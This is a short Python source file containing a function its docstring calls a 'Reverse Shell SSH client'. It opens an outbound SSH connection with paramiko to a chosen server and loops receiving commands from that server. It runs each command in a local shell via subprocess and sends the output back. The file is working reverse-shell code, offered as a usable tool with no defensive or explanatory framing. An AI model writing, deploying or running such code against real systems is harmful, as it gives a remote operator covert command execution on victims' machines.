import paramiko, subprocess

def ssh_shell(ip: str, port: int, username: str, password: str, timeout_pause: float):
    
     
    """
    Reverse Shell SSH client for connecting a remote SSH server and executing a command.
    
    Args:
      ip (str): ip address of the ssh server
      port (int): number port of the ssh server
      username (str): username of the ssh server
      password (str): password of the ssh serevr
      timeout_pause (float): time to pause between commands in seconds
      
    Example:
      >>> ssh_shell('127.0.0.1', 2222, 'user', 'pass', 5)

    """
    
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.WarningPolicy())
    client.connect(ip, port=port, username=username, password=password, allow_agent=False, look_for_keys=False, timeout=10)
    session = client.get_transport().open_session()
    session.send("Client Connection\n")
    print("Reverse shell ready.")
    
    while True:
        data = session.recv(1024)
        if not data:
            break
        cmd = data.decode('utf-8').strip()
        if cmd.lower() == 'exit':
            break
        
        try:
            result = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=timeout_pause)
            output = result.stdout + result.stderr or 'OK\n'
            session.send(output)
        except Exception as e:
            print(f"Error: {e}\n")
    
    client.close()
